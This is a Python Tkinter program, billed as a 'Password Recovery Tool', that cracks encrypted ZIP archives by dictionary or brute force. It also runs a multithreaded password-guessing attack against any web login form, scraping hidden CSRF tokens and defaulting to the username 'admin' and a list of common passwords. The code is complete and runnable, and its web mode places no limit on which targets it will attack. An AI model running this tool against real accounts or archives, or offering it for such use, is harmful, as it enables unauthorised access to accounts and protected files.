import tkinter as tk
from tkinter import filedialog, messagebox, scrolledtext
import threading, queue, time, os, zipfile, string, itertools, re
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    import requests
    REQUESTS_OK = True
except ImportError:
    REQUESTS_OK = False

try:
    import pyzipper
    PYZIPPER_OK = True
except ImportError:
    PYZIPPER_OK = False

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
WORDLIST_FILE = os.path.join(BASE_DIR, "passwords_list.txt")

BACKUP_PASSWORDS = [
    "123456", "password", "admin", "letmein", "qwerty", "abc123",
    "welcome", "root", "test", "secret", "pass123", "admin123"
]


def load_passwords(path):
    if not os.path.isfile(path):
        return BACKUP_PASSWORDS
    with open(path, "r", errors="ignore") as f:
        return [line.strip() for line in f if line.strip()]


def check_zip_password(zip_path, password):
    pwd = password.encode()
    try:
        if PYZIPPER_OK:
            with pyzipper.AESZipFile(zip_path) as zf:
                zf.extractall(pwd=pwd, path=os.devnull)
        else:
            with zipfile.ZipFile(zip_path) as zf:
                zf.read(zf.namelist()[0], pwd=pwd)
        return True
    except Exception:
        return False


class ZipCracker:
    def __init__(self, zip_path, log_q, stat_q):
        self.zip_path = zip_path
        self.log_q = log_q
        self.stat_q = stat_q
        self.stop_flag = threading.Event()
        self.result = None

    def dictionary_attack(self, wordlist_path, threads):
        passwords = load_passwords(wordlist_path)
        self.log_q.put(("INFO", f"Loaded {len(passwords)} passwords"))

        tried = 0
        start = time.time()

        with ThreadPoolExecutor(max_workers=threads) as pool:
            jobs = {pool.submit(check_zip_password, self.zip_path, p): p for p in passwords}

            for job in as_completed(jobs):
                if self.stop_flag.is_set():
                    break

                tried += 1
                password = jobs[job]

                if tried % 20 == 0:
                    speed = round(tried / (time.time() - start + 0.01))
                    self.stat_q.put((tried, speed))

                if job.result():
                    self.result = password
                    self.stop_flag.set()
                    self.log_q.put(("FOUND", f"Password found: {password}"))
                    return password

        self.log_q.put(("DONE", f"Finished. Tried {tried} passwords. No match."))
        return None

    def bruteforce_attack(self, charset, min_len, max_len, threads):
        tried = 0
        start = time.time()

        with ThreadPoolExecutor(max_workers=threads) as pool:
            for length in range(min_len, max_len + 1):
                if self.stop_flag.is_set():
                    break

                self.log_q.put(("INFO", f"Trying length {length}"))
                combos = itertools.product(charset, repeat=length)
                jobs = {}

                for combo in combos:
                    guess = "".join(combo)
                    jobs[pool.submit(check_zip_password, self.zip_path, guess)] = guess

                    if len(jobs) >= 200:
                        found = self._process_jobs(jobs, start)
                        tried += len(jobs)
                        jobs = {}
                        if found:
                            return found
                        if self.stop_flag.is_set():
                            break

                if jobs:
                    found = self._process_jobs(jobs, start)
                    tried += len(jobs)
                    if found:
                        return found

        self.log_q.put(("DONE", f"Finished. Tried {tried} combinations. No match."))
        return None

    def _process_jobs(self, jobs, start):
        for job in as_completed(jobs):
            guess = jobs[job]
            speed = round(len(jobs) / (time.time() - start + 0.01))
            self.stat_q.put((len(jobs), speed))

            if job.result():
                self.result = guess
                self.stop_flag.set()
                self.log_q.put(("FOUND", f"Password found: {guess}"))
                return guess
        return None


class WebLoginTester:
    def __init__(self, url, log_q, stat_q):
        self.url = url
        self.log_q = log_q
        self.stat_q = stat_q
        self.stop_flag = threading.Event()
        self.result = None

    def get_csrf_token(self, session):
        tokens = {}
        try:
            page = session.get(self.url, timeout=10).text
            for match in re.findall(r'<input[^>]+type=["\']hidden["\'][^>]*>', page):
                name = re.search(r'name=["\']([^"\']+)["\']', match)
                value = re.search(r'value=["\']([^"\']*)["\']', match)
                if name:
                    tokens[name.group(1)] = value.group(1) if value else ""
        except Exception:
            pass
        return tokens

    def try_login(self, username, password, user_field, pass_field, fail_text):
        try:
            session = requests.Session()
            tokens = self.get_csrf_token(session)
            data = {user_field: username, pass_field: password}
            data.update(tokens)
            response = session.post(self.url, data=data, timeout=10)
            return fail_text.lower() not in response.text.lower()
        except Exception:
            return False

    def run(self, username, wordlist_path, user_field, pass_field, fail_text, threads):
        if not REQUESTS_OK:
            self.log_q.put(("ERROR", "requests library missing. Run: pip install requests"))
            return None

        passwords = load_passwords(wordlist_path)
        self.log_q.put(("INFO", f"Testing {len(passwords)} passwords against {self.url}"))

        tried = 0
        start = time.time()

        with ThreadPoolExecutor(max_workers=threads) as pool:
            jobs = {
                pool.submit(self.try_login, username, p, user_field, pass_field, fail_text): p
                for p in passwords
            }

            for job in as_completed(jobs):
                if self.stop_flag.is_set():
                    break

                tried += 1
                password = jobs[job]

                if tried % 5 == 0:
                    speed = round(tried / (time.time() - start + 0.01))
                    self.stat_q.put((tried, speed))

                if job.result():
                    self.result = password
                    self.stop_flag.set()
                    self.log_q.put(("FOUND", f"Login successful: {username}:{password}"))
                    return password

        self.log_q.put(("DONE", f"Finished. Tried {tried} passwords. No match."))
        return None


COLORS = {
    "bg": "#0d1117", "panel": "#161b22", "border": "#30363d",
    "green": "#00ff41", "amber": "#e3b341", "red": "#f85149",
    "blue": "#58a6ff", "text": "#c9d1d9", "grey": "#8b949e",
}

TAG_COLORS = {"FOUND": COLORS["green"], "ERROR": COLORS["red"],
              "INFO": COLORS["blue"], "DONE": COLORS["amber"]}


class App:
    def __init__(self, root):
        self.root = root
        self.root.title("Password Recovery Tool")
        self.root.geometry("1000x680")
        self.root.configure(bg=COLORS["bg"])

        self.log_q = queue.Queue()
        self.stat_q = queue.Queue()
        self.engine = None
        self.running = False

        self.build_ui()
        self.poll()
        self.load_default_wordlist()

    def section(self, parent, title):
        frame = tk.LabelFrame(parent, text=title, bg=COLORS["panel"], fg=COLORS["grey"],
                               font=("Consolas", 10, "bold"), bd=1, relief="solid")
        frame.pack(fill="x", pady=6, padx=4)
        return frame

    def build_ui(self):
        top = tk.Frame(self.root, bg=COLORS["panel"], height=45)
        top.pack(fill="x")
        tk.Label(top, text="Password Recovery Tool", bg=COLORS["panel"], fg=COLORS["green"],
                 font=("Consolas", 14, "bold")).pack(side="left", padx=15, pady=10)

        main = tk.Frame(self.root, bg=COLORS["bg"])
        main.pack(fill="both", expand=True, padx=10, pady=10)

        left = tk.Frame(main, bg=COLORS["bg"], width=400)
        left.pack(side="left", fill="y")
        left.pack_propagate(False)

        right = tk.Frame(main, bg=COLORS["bg"])
        right.pack(side="right", fill="both", expand=True, padx=(10, 0))

        self.mode = tk.StringVar(value="zip")
        mode_box = self.section(left, "Mode")
        tk.Radiobutton(mode_box, text="ZIP Cracker", variable=self.mode, value="zip",
                       bg=COLORS["panel"], fg=COLORS["text"], selectcolor=COLORS["bg"],
                       command=self.switch_mode).pack(anchor="w", padx=5)
        tk.Radiobutton(mode_box, text="Web Login Tester", variable=self.mode, value="web",
                       bg=COLORS["panel"], fg=COLORS["text"], selectcolor=COLORS["bg"],
                       command=self.switch_mode).pack(anchor="w", padx=5)

        self.zip_frame = self.section(left, "ZIP Target")
        self.zip_path = tk.StringVar()
        row = tk.Frame(self.zip_frame, bg=COLORS["panel"])
        row.pack(fill="x", padx=5, pady=5)
        tk.Entry(row, textvariable=self.zip_path, bg="#0a0e14", fg=COLORS["text"],
                 insertbackground=COLORS["green"]).pack(side="left", fill="x", expand=True)
        tk.Button(row, text="Browse", command=self.browse_zip).pack(side="right", padx=4)

        self.attack_type = tk.StringVar(value="dictionary")
        tk.Radiobutton(self.zip_frame, text="Dictionary Attack", variable=self.attack_type,
                       value="dictionary", bg=COLORS["panel"], fg=COLORS["text"],
                       selectcolor=COLORS["bg"], command=self.toggle_bruteforce).pack(anchor="w", padx=5)
        tk.Radiobutton(self.zip_frame, text="Brute Force Attack", variable=self.attack_type,
                       value="bruteforce", bg=COLORS["panel"], fg=COLORS["text"],
                       selectcolor=COLORS["bg"], command=self.toggle_bruteforce).pack(anchor="w", padx=5)

        self.bf_frame = tk.Frame(self.zip_frame, bg=COLORS["panel"])
        self.bf_frame.pack(fill="x", padx=5, pady=5)
        self.use_lower = tk.BooleanVar(value=True)
        self.use_digits = tk.BooleanVar(value=True)
        self.use_upper = tk.BooleanVar(value=False)
        charset_row = tk.Frame(self.bf_frame, bg=COLORS["panel"])
        charset_row.pack(fill="x")
        tk.Checkbutton(charset_row, text="a-z", variable=self.use_lower, bg=COLORS["panel"],
                       fg=COLORS["text"], selectcolor=COLORS["bg"]).pack(side="left")
        tk.Checkbutton(charset_row, text="A-Z", variable=self.use_upper, bg=COLORS["panel"],
                       fg=COLORS["text"], selectcolor=COLORS["bg"]).pack(side="left")
        tk.Checkbutton(charset_row, text="0-9", variable=self.use_digits, bg=COLORS["panel"],
                       fg=COLORS["text"], selectcolor=COLORS["bg"]).pack(side="left")

        length_row = tk.Frame(self.bf_frame, bg=COLORS["panel"])
        length_row.pack(fill="x", pady=4)
        tk.Label(length_row, text="Min:", bg=COLORS["panel"], fg=COLORS["grey"]).pack(side="left")
        self.min_len = tk.StringVar(value="1")
        tk.Entry(length_row, textvariable=self.min_len, width=4).pack(side="left", padx=4)
        tk.Label(length_row, text="Max:", bg=COLORS["panel"], fg=COLORS["grey"]).pack(side="left")
        self.max_len = tk.StringVar(value="4")
        tk.Entry(length_row, textvariable=self.max_len, width=4).pack(side="left", padx=4)
        self.bf_frame.pack_forget()

        self.web_frame = self.section(left, "Web Login Target")
        tk.Label(self.web_frame, text="Login URL:", bg=COLORS["panel"], fg=COLORS["grey"]).pack(anchor="w", padx=5)
        self.url_var = tk.StringVar(value="http://localhost/login")
        tk.Entry(self.web_frame, textvariable=self.url_var, bg="#0a0e14",
                 fg=COLORS["text"]).pack(fill="x", padx=5, pady=2)

        tk.Label(self.web_frame, text="Username:", bg=COLORS["panel"], fg=COLORS["grey"]).pack(anchor="w", padx=5)
        self.username_var = tk.StringVar(value="admin")
        tk.Entry(self.web_frame, textvariable=self.username_var, bg="#0a0e14",
                 fg=COLORS["text"]).pack(fill="x", padx=5, pady=2)

        field_row = tk.Frame(self.web_frame, bg=COLORS["panel"])
        field_row.pack(fill="x", padx=5, pady=2)
        tk.Label(field_row, text="User field:", bg=COLORS["panel"], fg=COLORS["grey"]).pack(side="left")
        self.user_field = tk.StringVar(value="username")
        tk.Entry(field_row, textvariable=self.user_field, width=10).pack(side="left", padx=4)
        tk.Label(field_row, text="Pass field:", bg=COLORS["panel"], fg=COLORS["grey"]).pack(side="left")
        self.pass_field = tk.StringVar(value="password")
        tk.Entry(field_row, textvariable=self.pass_field, width=10).pack(side="left", padx=4)

        tk.Label(self.web_frame, text="Fail text (shown on wrong login):",
                 bg=COLORS["panel"], fg=COLORS["grey"]).pack(anchor="w", padx=5)
        self.fail_text = tk.StringVar(value="Invalid")
        tk.Entry(self.web_frame, textvariable=self.fail_text, bg="#0a0e14",
                 fg=COLORS["text"]).pack(fill="x", padx=5, pady=2)
        self.web_frame.pack_forget()

        wl_box = self.section(left, "Wordlist")
        row2 = tk.Frame(wl_box, bg=COLORS["panel"])
        row2.pack(fill="x", padx=5, pady=5)
        self.wordlist_path = tk.StringVar()
        tk.Entry(row2, textvariable=self.wordlist_path, bg="#0a0e14",
                 fg=COLORS["text"]).pack(side="left", fill="x", expand=True)
        tk.Button(row2, text="Browse", command=self.browse_wordlist).pack(side="right", padx=4)

        engine_box = self.section(left, "Threads")
        self.threads = tk.IntVar(value=8)
        tk.Scale(engine_box, from_=1, to=32, orient="horizontal", variable=self.threads,
                 bg=COLORS["panel"], fg=COLORS["text"]).pack(fill="x", padx=5)

        btn_row = tk.Frame(left, bg=COLORS["bg"])
        btn_row.pack(fill="x", pady=10)
        self.start_btn = tk.Button(btn_row, text="START ATTACK", bg=COLORS["green"], fg="black",
                                    font=("Consolas", 11, "bold"), command=self.start_attack)
        self.start_btn.pack(side="left", fill="x", expand=True, padx=4)
        self.stop_btn = tk.Button(btn_row, text="STOP", bg=COLORS["red"], fg="white",
                                   font=("Consolas", 11, "bold"), state="disabled", command=self.stop_attack)
        self.stop_btn.pack(side="right", fill="x", expand=True, padx=4)

        tk.Label(right, text="Output", bg=COLORS["bg"], fg=COLORS["grey"],
                 font=("Consolas", 10, "bold")).pack(anchor="w")
        self.output = scrolledtext.ScrolledText(right, bg="#0a0e14", fg=COLORS["text"],
                                                  font=("Consolas", 10), state="disabled")
        self.output.pack(fill="both", expand=True)
        for tag, color in TAG_COLORS.items():
            self.output.tag_config(tag, foreground=color)

        status = tk.Frame(self.root, bg=COLORS["panel"], height=28)
        status.pack(fill="x", side="bottom")
        self.tried_label = tk.Label(status, text="Tried: 0", bg=COLORS["panel"], fg=COLORS["grey"])
        self.tried_label.pack(side="left", padx=10)
        self.speed_label = tk.Label(status, text="Speed: 0/s", bg=COLORS["panel"], fg=COLORS["green"])
        self.speed_label.pack(side="left", padx=10)
        self.state_label = tk.Label(status, text="IDLE", bg=COLORS["panel"], fg=COLORS["grey"])
        self.state_label.pack(side="left", padx=10)

    def switch_mode(self):
        if self.mode.get() == "zip":
            self.zip_frame.pack(fill="x", pady=6, padx=4)
            self.web_frame.pack_forget()
        else:
            self.web_frame.pack(fill="x", pady=6, padx=4)
            self.zip_frame.pack_forget()

    def toggle_bruteforce(self):
        if self.attack_type.get() == "bruteforce":
            self.bf_frame.pack(fill="x", padx=5, pady=5)
        else:
            self.bf_frame.pack_forget()

    def browse_zip(self):
        path = filedialog.askopenfilename(filetypes=[("ZIP files", "*.zip")])
        if path:
            self.zip_path.set(path)

    def browse_wordlist(self):
        path = filedialog.askopenfilename(filetypes=[("Text files", "*.txt")])
        if path:
            self.wordlist_path.set(path)

    def load_default_wordlist(self):
        if os.path.isfile(WORDLIST_FILE):
            self.wordlist_path.set(WORDLIST_FILE)
            count = len(load_passwords(WORDLIST_FILE))
            self.log("INFO", f"Loaded default wordlist ({count} passwords)")
        else:
            self.log("ERROR", "passwords_list.txt not found, using backup list")

    def start_attack(self):
        if self.running:
            return

        wordlist = self.wordlist_path.get() or WORDLIST_FILE

        if self.mode.get() == "zip":
            if not os.path.isfile(self.zip_path.get()):
                messagebox.showerror("Error", "Select a valid ZIP file")
                return
        else:
            if not self.url_var.get().startswith("http"):
                messagebox.showerror("Error", "Enter a valid URL")
                return

        self.output.config(state="normal")
        self.output.delete("1.0", "end")
        self.output.config(state="disabled")
        self.running = True
        self.start_btn.config(state="disabled")
        self.stop_btn.config(state="normal")
        self.state_label.config(text="RUNNING", fg=COLORS["green"])

        threading.Thread(target=self.worker, args=(wordlist,), daemon=True).start()

    def worker(self, wordlist):
        threads = self.threads.get()

        if self.mode.get() == "zip":
            self.engine = ZipCracker(self.zip_path.get(), self.log_q, self.stat_q)
            if self.attack_type.get() == "dictionary":
                self.engine.dictionary_attack(wordlist, threads)
            else:
                charset = ""
                if self.use_lower.get():
                    charset += string.ascii_lowercase
                if self.use_upper.get():
                    charset += string.ascii_uppercase
                if self.use_digits.get():
                    charset += string.digits
                try:
                    lo, hi = int(self.min_len.get()), int(self.max_len.get())
                except ValueError:
                    lo, hi = 1, 4
                self.engine.bruteforce_attack(charset, lo, hi, threads)
        else:
            self.engine = WebLoginTester(self.url_var.get(), self.log_q, self.stat_q)
            self.engine.run(self.username_var.get(), wordlist, self.user_field.get(),
                            self.pass_field.get(), self.fail_text.get(), min(threads, 8))

        self.log_q.put(("STOP", ""))

    def stop_attack(self):
        if self.engine:
            self.engine.stop_flag.set()
        self.reset_state()

    def reset_state(self):
        self.running = False
        self.start_btn.config(state="normal")
        self.stop_btn.config(state="disabled")
        self.state_label.config(text="IDLE", fg=COLORS["grey"])

    def poll(self):
        try:
            while True:
                tag, msg = self.log_q.get_nowait()
                if tag == "STOP":
                    self.reset_state()
                else:
                    self.log(tag, msg)
        except queue.Empty:
            pass

        try:
            while True:
                tried, speed = self.stat_q.get_nowait()
                self.tried_label.config(text=f"Tried: {tried}")
                self.speed_label.config(text=f"Speed: {speed}/s")
        except queue.Empty:
            pass

        self.root.after(150, self.poll)

    def log(self, tag, message):
        self.output.config(state="normal")
        self.output.insert("end", f"[{tag}] {message}\n", tag)
        self.output.see("end")
        self.output.config(state="disabled")


if __name__ == "__main__":
    root = tk.Tk()
    app = App(root)
    root.mainloop()
